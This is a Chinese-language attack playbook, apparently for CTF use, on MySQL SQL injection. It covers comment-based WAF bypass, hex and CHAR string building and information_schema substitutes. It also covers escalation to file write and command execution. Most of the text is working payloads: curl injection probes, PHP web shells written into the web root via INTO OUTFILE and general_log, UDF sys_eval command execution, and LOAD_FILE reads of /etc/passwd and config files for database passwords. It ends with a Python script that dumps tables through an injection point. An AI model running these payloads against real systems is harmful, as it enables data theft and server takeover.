---
title: MySQL 专有手法：注释混淆、元数据替代、group_concat 截断与 FILE/general_log/UDF 提权
categories: ["web"]
topics: ["版本化注释与混淆", "十六进制与 CHAR 构造", "information_schema 权限差异", "group_concat_max_len 截断", "secure_file_priv 与 FILE 权限", "general_log 写 shell 与 UDF"]
signals: ["You have an error in your SQL syntax ... MySQL", "/*!50000union*/ 生效", "group_concat 结果被截断", "__OUTFILE__ 或 SELECT @@secure_file_priv", "ERROR 1290 secure-file-priv", "CREATE FUNCTION ... SONAME"]
load_when: 已确认或怀疑目标是 MySQL 5.6/5.7/8.x，需要选择注释混淆、用 innodb_table_stats 替代 information_schema、处理 group_concat 截断、判断 FILE/SUPER 权限、或用 general_log/UDF 落地时加载。
---

# MySQL 专有手法：从语法糖到落地

> **适用版本**：MySQL 5.6 / 5.7 / 8.0–8.4（MariaDB 10.x 多数兼容，差异处单列）
> **最后更新**：2026-12-06
> **覆盖**：注释与版本化注释、数字/字符串构造、元数据权限差异与 MySQL 8 替代、`group_concat_max_len` 截断、`FILE` 与 `secure_file_priv`、`general_log` 写 shell、`UDF`、`sql_mode` 对转义的破坏
> **参考**：见文末「参考来源」

## 识别与 Triage

**MySQL 指纹**：`You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version`、`Unknown column`、`Table 'db.t' doesn't exist`、`#1064` 前缀（phpMyAdmin 会重排错误）、`@@version_comment` 含 `MySQL Community Server`。

**方言级行为**（比错误文案可靠）：

- `SELECT 1-- -` 后返回正常、`SELECT 1--` 报错 → `--` 后必须有空白，这是 MySQL 的硬规则。
- `SELECT 'a' 'b'` 返回 `ab` → 相邻字符串拼接（MySQL 独有）。
- `SELECT 1#` 能注释掉尾部 → `#` 是行注释（经 URL 需 `%23`）。
- `SELECT /*!50000 1*/` 返回 1、`SELECT /*!99999 1*/` 报错 → 版本化注释可执行。
- `SELECT 0x41` 返回 `A` → 十六进制在字符串上下文即字符串。

```bash
# 一次请求确认方言 + 版本 + 关键变量
curl -s -G --data-urlencode "q=1 UNION SELECT @@version,@@version_comment,@@sql_mode,@@secure_file_priv,@@plugin_dir,current_user()-- -" "http://T/p?id=1"
curl -s -G --data-urlencode "q=1/*!50000 UNION*//*!50000 SELECT*/1,2,3-- -" "http://T/p?id=1"   # 版本化注释是否可执行
curl -s -G --data-urlencode "q=1 AND (SELECT 1 FROM (SELECT SLEEP(0.5))a)-- -" "http://T/p?id=1"   # 子查询可用性
```

| 指纹/现象 | 含义 | 下一步 |
| --- | --- | --- |
| `@@version` 以 `5.7.` 开头 | `PROCEDURE ANALYSE()` 仍可用（5.7.18 起废弃） | 试 `LIMIT 1,1 PROCEDURE ANALYSE()` |
| `@@version` 以 `8.0.` 开头 | 无 `PROCEDURE ANALYSE`、`mysql.func` 语义变化 | 转 `innodb_table_stats` |
| `@@secure_file_priv` 为 `/var/lib/mysql-files/` | `INTO OUTFILE` 只能落该目录 | 转 `general_log` |
| `@@secure_file_priv` 为 `NULL` | 无路径限制（部分老包/Docker） | 直接写 web 目录 |
| `@@secure_file_priv` 为 `''` | 文件导入导出被禁用 | 只能 UDF/日志 |
| 报 `ERROR 1290` | 命中 `secure_file_priv` 限制 | 换目录或换手法 |
| `#` 与 `-- ` 均可用 | 非 ANSI 模式 | 可放心用 `#` 缩短 payload |
| `@@sql_mode` 含 `NO_BACKSLASH_ESCAPES` | 反斜杠不再转义引号 | `\` 直接闭合，绕过 GPC |

## 核心知识点

### 1. 注释与混淆

| 形式 | 语义 | 注入用途 |
| --- | --- | --- |
| `#` | 行注释到结尾 | 等价 `-- `，URL 中需 `%23` |
| `-- ` / `-- -` | 行注释，`--` 后必须空白 | 万能闭合；`--+` 在 URL 里解成 `-- ` |
| `/* */` | 块注释 | 断开关键字：`UN/**/ION`、`SEL/**/ECT` |
| `/*! */` | 可执行注释（内容照跑） | 空壳，长度换行绕过 |
| `/*!50000 union*/` | 版本化注释：版本 ≥5.00.00 才执行 | 绕 `union` 关键字过滤同时保语法 |
| `/*!12345select*/` | 版本 <12.34.5 时才执行 | 反向利用（构造“注释掉”的效果） |
| `;%00` | 空字节截断（旧 PHP/驱动） | 残留在后端拼串时截断尾部 |

```sql
/*!50000UNION*//*!50000SELECT*/1,2,3-- -
1 UNION/**/SELECT/**/1,2,3-- -
1 /*!UNION*/ /*!SELECT*/ 1,2,3-- -
1 UNION%0aSELECT%0a1,2,3-- -            -- 换行替代空格
```

要点：版本号是**五位数**（`50000`=5.0.0），非完整版本；`/*!*/` 等价空字节，用于绕过长度/关键词双段校验。

### 2. 数字与字符串构造

```sql
SELECT 0x61646d696e;                 -- admin（十六进制字面量即字符串）
SELECT 0b1010;                       -- 10
SELECT UNHEX('61646d696e');          -- admin，绕引号+关键字双过滤
SELECT CHAR(97,100,109,105,110);     -- admin，绕 0x 过滤
SELECT CONCAT_WS('',CHAR(97),'dmin');-- admin，绕 CONCAT 单独过滤
SELECT 0x41+0;                       -- 65，转数字上下文
SELECT 'a' 'b';                      -- ab（相邻字符串自动拼接）
SELECT 1e1;                          -- 10.0，数字别名字面量
```

判读：`0x...` 在字符串上下文是字符、数字上下文是大整数——放错位置拿到 `1.58e+19` 类怪值；`CHAR()` 返回 binary 串，比较时注意 collation。

### 3. information_schema 的权限差异与 MySQL 8 替代

`information_schema` 不是真实表，是**按当前用户权限动态生成**的视图层：

- `TABLES`/`COLUMNS` 只列你有权的对象；`SCHEMATA` 同。
- `PROCESSLIST` 无 `PROCESS` 权限时只显示自己的线程（抢 admin 会话要 `PROCESS`）。
- `USER_PRIVILEGES` 看的是 grantee 视角；`mysql.user` 需 `SELECT` on `mysql`。
- `FILES` 需要 `PROCESS`；`ROUTINES` 只列你可见的存储过程。
- MySQL 8 起数据字典改为真实表（`mysql.tables`/`mysql.columns`），普通账号直接读会失败——此时回到 `information_schema`。

`information_schema` 被拦（WAF 关键字）时的替代：

```sql
-- MySQL 8：InnoDB 统计表，普通 SELECT 可读，无 information_schema 关键字
SELECT database_name,table_name,n_rows FROM mysql.innodb_table_stats WHERE database_name=database();
-- 列名固定：database_name, table_name, last_update, n_rows, clustered_index_size, sum_of_other_index_sizes
SELECT name FROM mysql.innodb_index_stats WHERE database_name=database() LIMIT 5;   -- 索引名
-- 无表名时用 performance_schema 反查（需 SELECT 权限）
SELECT object_name FROM performance_schema.table_io_waits_summary_by_table LIMIT 5;
```

限制（需实测）：只含 InnoDB 表，依赖持久化统计与 `innodb_stats_auto_recalc`；视图、临时表、新表可能不在其中，部分 8.0 版本权限亦有收敛。

### 4. group_concat_max_len：静默截断

```sql
SELECT @@group_concat_max_len;                   -- 默认 1024（字节），最小 4
SET SESSION group_concat_max_len=1000000;       -- 会话可动态改，不需重启
SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database();
SELECT SUBSTRING(GROUP_CONCAT(table_name),1025,1024) FROM information_schema.tables WHERE table_schema=database();  -- 分段取
```

截断症状：结果被**整齐地停在 1024 字节**处，或伴随 `Row 1 was cut by GROUP_CONCAT()` 警告（在栈错误里可能露出来）。对策三条：`SET SESSION` 放大；`SUBSTRING(...,n,1024)` 按序分段；改用 `LIMIT 0,20` 单行取（`SELECT table_name FROM information_schema.tables LIMIT 3,1`）再拼。

注意：`SET` 需堆叠（`mysqli_multi_query`/`PDO::MYSQL_ATTR_MULTI_STATEMENTS`）；8.0 可用 `/*+ SET_VAR(group_concat_max_len=1000000) */` 免堆叠。

### 5. FILE 权限、secure_file_priv 与三个文件函数

| 项 | 语义 | 判定 |
| --- | --- | --- |
| `FILE` 权限 | 读写服务器文件的总开关 | `SELECT * FROM information_schema.user_privileges WHERE privilege_type='FILE'` |
| `secure_file_priv` | 路径白名单；`NULL`=不限，`''`=禁用，否则只允许该目录 | `SELECT @@secure_file_priv` |
| `LOAD_FILE(p)` | 读文件，失败返回 `NULL`（无报错，易误判） | `SELECT LENGTH(LOAD_FILE('/etc/passwd'))` |
| `INTO OUTFILE` | 写文件，**目标必须不存在** | 报 `File '...' already exists`（1086）即路径可写 |
| `INTO DUMPFILE` | 写单行无分隔符，适合二进制 | 写 shell 时优于 OUTFILE（无换行/转义） |

```sql
SELECT @@secure_file_priv, @@plugin_dir, @@datadir, @@basedir;
SELECT LOAD_FILE('/var/www/html/config.php');                    -- 读源码找 DB 口令
SELECT '<?php system($_GET[0]);?>' INTO OUTFILE '/var/www/html/a.php';
SELECT 0x3c3f70687020706870696e666f28293b3f3e INTO DUMPFILE '/var/www/html/i.php';   -- 十六进制绕引号/WAF
```

失败分支：`ERROR 1290 ... --secure-file-priv option` → 换白名单目录或转 `general_log`；`ERROR 1 Can't create/write to file` → 目录不可写或被 AppArmor/SELinux 拦；`LOAD_FILE` 为 `NULL` → 无权限/文件不存在/超 `max_allowed_packet`。

### 6. general_log 写 shell

```sql
SET GLOBAL log_output='FILE';
SET GLOBAL general_log_file='/var/www/html/x.php';
SET GLOBAL general_log=1;
SELECT '<?php system($_GET[0]);?>';        -- 这条语句本身被写进日志 = 落盘
SET GLOBAL general_log=0;
```

前提：`SUPER`（8.0 为 `SYSTEM_VARIABLES_ADMIN`）+ 目录 mysqld 可写 + 路径合法；`slow_query_log_file` 同理但需 `long_query_time=0`。失败分支：`ERROR 1227 ... need ... SUPER` → 放弃全局变量；`log_output='TABLE'` 时日志进 `mysql.general_log`，先改回 `FILE`。

### 7. UDF 提权

```sql
SELECT @@plugin_dir;                                   -- 通常是 /usr/lib/mysql/plugin/
-- 前提：能把 .so/.dll 写进 plugin_dir（OUTFILE/DUMPFILE/日志/其它通道）
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.so';
SELECT sys_eval('id');
DROP FUNCTION sys_eval;
```

权限前置：`CREATE FUNCTION ... SONAME` 需 `INSERT` on `mysql`（写 `mysql.func`）；写 `plugin_dir` 需 `FILE` 且在 `secure_file_priv` 内——两者常不同时成立，是本链最常见失败点。库提供 `sys_eval`/`sys_exec`，Windows 用 `.dll`；一旦落盘即任意命令执行。

### 8. sql_mode：让转义失效的开关

| 模式 | 影响 | 注入利用 |
| --- | --- | --- |
| `NO_BACKSLASH_ESCAPES` | `\` 不再是转义符 | `\'` 变成“反斜杠+闭合引号”，直接逃逸 |
| `ANSI_QUOTES` | `"` 变标识符引号 | 双引号包裹的注入点失效，改单引号 |
| `PIPES_AS_CONCAT` | `\|\|` 变字符串拼接 | 拼 `0x`/`CHAR()` 绕过逗号过滤 |
| `IGNORE_SPACE` | 函数名与 `(` 可隔空格 | `sleep (3)`、`extractvalue (1,...)` 绕 `sleep(` 检测 |
| `ONLY_FULL_GROUP_BY` | 非聚合列须进聚合 | `GROUP BY` 报错通道要用 `ANY_VALUE()` |

判读：`@@sql_mode` 与 `@@SESSION.sql_mode` 可能不同（连接池改过）。`NO_BACKSLASH_ESCAPES` 下经典组合是 `id=1\' OR 1=1-- -`：默认模式安全、该模式下逃逸——两套 payload 各试一次。

### 9. 宽字节与前缀（一句带过）

GBK 下 `%bf%27` 被转义成 `%bf%5c%27`，`bf5c` 合字吞掉反斜杠而 `'` 逃逸——**只在该列与连接字符集均为 GBK**（`SET NAMES gbk`）时成立；细节见 `web-php-tricks.md`。

## 攻击链与解题流程

### Step 1 定版本与关键变量

**目的**：一次拿全 `version`/`sql_mode`/`secure_file_priv`/`plugin_dir`/`current_user`，决定后续全部手法分支。
**命令**
```bash
curl -s -G --data-urlencode "id=1 UNION SELECT @@version,@@sql_mode,@@secure_file_priv,@@plugin_dir,current_user()-- -" "http://T/p"
```
**失败分支**
- 列数不符：先用 `ORDER BY N` 二分（见 `web-sqli-context-orderby-limit.md`）。
- UNION 被拦：退成 `AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -` 报错带出。
- 完全无回显：改时间盲注，把每个变量编码成 `ASCII()` 比较。

### Step 2 确认读能力边界

**目的**：判断 `information_schema` 是否可读、`FILE` 是否可写、`mysql` 库是否可读。
**命令**
```sql
SELECT COUNT(*) FROM information_schema.tables;
SELECT * FROM information_schema.user_privileges WHERE privilege_type IN ('FILE','SUPER','PROCESS');
SELECT COUNT(*) FROM mysql.user;
SELECT LENGTH(LOAD_FILE('/etc/passwd'));
```
**失败分支**
- `information_schema` 被关键字拦截：用 `mysql.innodb_table_stats`/`performance_schema` 替代（§3）。
- `mysql.user` 不可读：用 `CURRENT_USER()`/`USER()` 与 `SHOW GRANTS`（需堆叠或堆叠不可用时靠报错）判权限。
- `LOAD_FILE` 全 `NULL`：无 `FILE` 或无读权限，直接放弃文件链，转 UDF/日志。

### Step 3 选数据提取通道

**目的**：在「UNION 回显 / 报错 / 盲注」里选最省请求的一条，并把 `group_concat` 截断处理好。
**命令**
```sql
SELECT GROUP_CONCAT(table_name SEPARATOR 0x7c) FROM information_schema.tables WHERE table_schema=database();
SELECT SUBSTRING(GROUP_CONCAT(table_name),1025,1024) FROM information_schema.tables WHERE table_schema=database();
SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 5,1;
```
**失败分支**
- 结果整齐停在 1024 字节：`group_concat_max_len` 截断（§4），改 `SUBSTRING` 分段或 `LIMIT` 单行。
- 分隔符被过滤：`SEPARATOR 0x7c`（`|`）替代默认逗号。
- 只有 1 列回显：把所有字段 `CONCAT_WS(0x7c,...)` 压成一列。

### Step 4 提权到文件或命令

**目的**：按 Step 1 的 `secure_file_priv`/`plugin_dir` 结果，选一条确定性最高的落地链。
**命令**
```sql
SELECT '<?php system($_GET[0]);?>' INTO OUTFILE '/var/www/html/a.php';      -- ① FILE + 目录可写
SET GLOBAL general_log_file='/var/www/html/s.php'; SET GLOBAL general_log=1; -- ② SUPER + 目录可写
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.so';        -- ③ FILE + INSERT on mysql
```
**失败分支**
- ① 报 1290：`secure_file_priv` 非空——看 `@@datadir` 下能否落，或转 ②。
- ② 报 1227：无 `SUPER`——回 Step 2 找 `FILE`，或利用应用自身「上传+包含」。
- ③ 报 `Can't open shared library`：`plugin_dir` 不存在/架构不符/未 `chmod`，此时基本只能靠应用层。

### Step 5 校验与清理

**目的**：确认落地生效、避免留下可被反查的痕迹（CTF 里主要是确认拿到 flag）。
**命令**
```bash
curl -s "http://T/a.php?0=id" | head -3
curl -s -G --data-urlencode "id=1 UNION SELECT sys_eval('id'),2,3-- -" "http://T/p"
```
**失败分支**
- 404：写到了非 web 根目录（看 `@@datadir`/`@@basedir` 与实际站点根差异）。
- 500：shell 内容被 `<?` 过滤截断——改 `0x` 十六进制整体写 DUMPFILE。
- 命令无输出：`sys_eval` 返回空（stderr 不捕获），改 `sys_exec('id > /tmp/o')` 再读。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| 关键字被拦 | WAF 拦 `union`/`select` | `/*!50000union*/`、`UN/**/ION`、大小写混写 |
| 空格被拦 | 拦空格与 `+` | `%0a`/`%09`/`%0d`、`/**/`、括号 `SELECT(1)` |
| 引号被拦 | `'` `"` 全拦 | `0x...`、`CHAR()`、`UNHEX()`、`CONCAT_WS` |
| 逗号被拦 | `substr`/`limit` 里的逗号 | `SUBSTR(x FROM 1 FOR 1)`、`LIMIT 1 OFFSET 1`、`JOIN` 替代 |
| `information_schema` 被拦 | 关键字黑名单 | `mysql.innodb_table_stats`、`performance_schema`、`SHOW TABLES` |
| `group_concat` 截断 | 默认 1024 | `SET SESSION`、`SUBSTRING` 分段、`LIMIT n,1` |
| `OUTFILE` 写不进 | `secure_file_priv` 非空 | 写白名单目录 + 应用包含；或 `general_log` |
| `sleep` 被拦 | 函数黑名单 | `BENCHMARK`、`GET_LOCK`、重查询自造延时 |
| 报错函数被拦 | `extractvalue`/`updatexml` 黑名单 | `GTID_SUBSET`、`JSON_KEYS`、`exp(~0)`（5.7）溢出 |

## 工具与脚本模板

### 依赖与版本

| 工具/库 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| mysql client | 8.x | 直连复核 | `--default-character-set=gbk` 测宽字节 |
| curl | 8.x | 注入探针 | 一律 `--data-urlencode` |
| python | 3.11+ | 分段拖库脚本 | 只用标准库 + requests |

### 模板：group_concat 分段全量拖库（python）

```python
import re, sys, requests

BASE, PARAM = "http://T/p", "id"
S = requests.Session()

def q(sql):
    """把 sql 塞进 UNION 注入点，返回第一列字符串。"""
    payload = f"-1 UNION SELECT ({sql}),2,3-- -"
    t = S.get(BASE, params={PARAM: payload}, timeout=10).text
    m = re.search(r"<td>(.*?)</td>", t, re.S)
    if not m:
        sys.exit("回显解析失败，检查列位置/包裹标签")
    return m.group(1).strip()

def dump_concatenated(sql, chunk=1024, maxround=40):
    """绕 group_concat_max_len：按 1024 字节窗口续取，直到取空。"""
    out, pos = "", 1
    for _ in range(maxround):
        piece = q(f"SUBSTRING(({sql}),{pos},{chunk})")
        if not piece:
            break
        out += piece
        pos += chunk
        if len(piece) < chunk:
            break
    return out

if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else \
        "SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()"
    print(dump_concatenated(target))
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `--` 当行注释 | 语句整体报语法错 | MySQL 要求 `--` 后有空白：`-- -`、`--+`、`%23` |
| 以为 `0x41` 永远是字符串 | 数字上下文得到 `65`/科学计数 | `SELECT CHARSET(0x41)`、`SELECT 0x41+0` |
| `LOAD_FILE` 返回 NULL 就当无权限 | 无报错，难以区分原因 | 分别试 `/etc/passwd`、`@@datadir` 下已知文件、`LENGTH()` |
| `group_concat` 结果“看起来完整” | 恰好 1024 字节被截断 | 比对 `LENGTH()` 与 `@@group_concat_max_len`，看是否整除 |
| 忽略 `NO_BACKSLASH_ESCAPES` | 准备好的 `\'` payload 打不动 | `SELECT @@sql_mode` 后再选 payload |
| `INTO OUTFILE` 覆盖已有文件 | `File ... already exists`（1086） | 每次换文件名；或 `INTO DUMPFILE` |
| 用 OUTFILE 写二进制 | 出现 `\n` 被改写、`\0` 截断 | 二进制一律 `DUMPFILE` + `0x` |
| `general_log` 已指向表 | `general_log_file` 改了也没落盘 | 先 `SET GLOBAL log_output='FILE'` |
| 认为 `CREATE FUNCTION` 只要 FILE | 报 `Access denied ... mysql` | 需 `INSERT` on `mysql`；先 `SHOW GRANTS` |
| 在 8.0 上试 `PROCEDURE ANALYSE` | 1064 语法错 | `SELECT @@version` 再决定 |

## 进阶方向

- `sql_mode` 的组合爆炸（`NO_BACKSLASH_ESCAPES` + `ANSI_QUOTES`）值得做成 payload 生成器，输入 `@@sql_mode` 输出可用闭合方案。
- MySQL 8 的 `mysql.innodb_table_stats` 与 `performance_schema` 作替代通道时，表名枚举完整性依赖统计刷新，建议记录各版本实测覆盖度（当前为「需实测」）。
- 文件落地与 OOB 的通道选择见 `web-sqli-oob-exfil.md`；WAF 词法绕过的通用手法见 `web-sqli-waf-bypass.md`；通用流程与五方言对照见 `web-sqli.md`；写 shell/UDF 的完整落地链见 `web-sql-writefile-rce.md`。

## 参考来源

1. MySQL 8.0 Reference Manual — Server System Variables（`group_concat_max_len` 默认 1024、`secure_file_priv`、`sql_mode`）— https://dev.mysql.com/doc/refman/8.0/en/server-system-variables.html （访问于 2026-12-06）
2. MySQL 8.0 Reference Manual — Comments（`#`、`-- `、`/*! */` 版本化注释）— https://dev.mysql.com/doc/refman/8.0/en/comments.html （访问于 2026-12-06）
3. MySQL 8.0 Reference Manual — The INFORMATION_SCHEMA TABLES Table 与权限过滤说明 — https://dev.mysql.com/doc/refman/8.0/en/information-schema-tables-table.html （访问于 2026-12-06）
4. MySQL 8.0 Reference Manual — InnoDB Persistent Statistics（`innodb_table_stats` 列定义）— https://dev.mysql.com/doc/refman/8.0/en/innodb-persistent-stats.html （访问于 2026-12-06）
5. MySQL 8.0 Reference Manual — SELECT ... INTO OUTFILE / LOAD_FILE / secure_file_priv — https://dev.mysql.com/doc/refman/8.0/en/select-into.html （访问于 2026-12-06）
6. MySQL 8.0 Reference Manual — The General Query Log（`general_log`/`log_output` 默认值）— https://dev.mysql.com/doc/refman/8.0/en/query-log.html （访问于 2026-12-06）
7. MySQL 8.0 Reference Manual — CREATE FUNCTION ... SONAME（需 INSERT on mysql）— https://dev.mysql.com/doc/refman/8.0/en/create-function-loadable.html （访问于 2026-12-06）
